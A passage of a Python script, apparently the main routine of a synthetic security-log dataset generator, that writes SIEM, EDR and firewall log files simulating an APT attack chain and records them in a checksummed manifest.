    manifest_file = METADATA_DIR / "synthetic_dataset_manifest.json"

    # 3. Generate files
    csv_count = generate_siem_csv(csv_file)
    print(f"Generated SIEM CSV: {csv_file.name} ({csv_count} records)")

    edr_count = generate_edr_json(edr_file)
    print(f"Generated EDR JSON: {edr_file.name} ({edr_count} records)")

    syslog_count = generate_syslog(syslog_file)
    print(f"Generated SYSLOG: {syslog_file.name} ({syslog_count} records)")

    generate_ground_truth_metadata(gt_file)
    print(f"Generated Ground Truth: {gt_file.name}")

    # 4. Generate manifest with checksums
    files_info = [
        {
            "filename": csv_file.name,
            "relative_path": str(csv_file.relative_to(PROJECT_ROOT)).replace("\\", "/"),
            "format": "CSV",
            "log_source": "SIEM_CSV",
            "record_count": csv_count,
            "size_bytes": csv_file.stat().st_size,
            "sha256": sha256_file(csv_file),
            "description": "Multi-source normalized SIEM log capturing business traffic and 5-stage APT attack chain."
        },
        {
            "filename": edr_file.name,
            "relative_path": str(edr_file.relative_to(PROJECT_ROOT)).replace("\\", "/"),
            "format": "JSON",
            "log_source": "EDR",
            "record_count": edr_count,
            "size_bytes": edr_file.stat().st_size,
            "sha256": sha256_file(edr_file),
            "description": "Windows EDR telemetry (NDJSON) recording process creation, LSASS dumping, and service installation."
        },
        {
            "filename": syslog_file.name,
            "relative_path": str(syslog_file.relative_to(PROJECT_ROOT)).replace("\\", "/"),
            "format": "SYSLOG",
            "log_source": "FIREWALL",
            "record_count": syslog_count,
            "size_bytes": syslog_file.stat().st_size,
            "sha256": sha256_file(syslog_file),
            "description": "RFC 5424 formatted perimeter firewall and mail gateway events."
        }
    ]
    generate_manifest(manifest_file, files_info)
    print(f"Generated Manifest: {manifest_file.name}")

    print("=" * 60)
    print("Dataset generation completed successfully.")
    print("=" * 60)


if __name__ == "__main__":
    main()

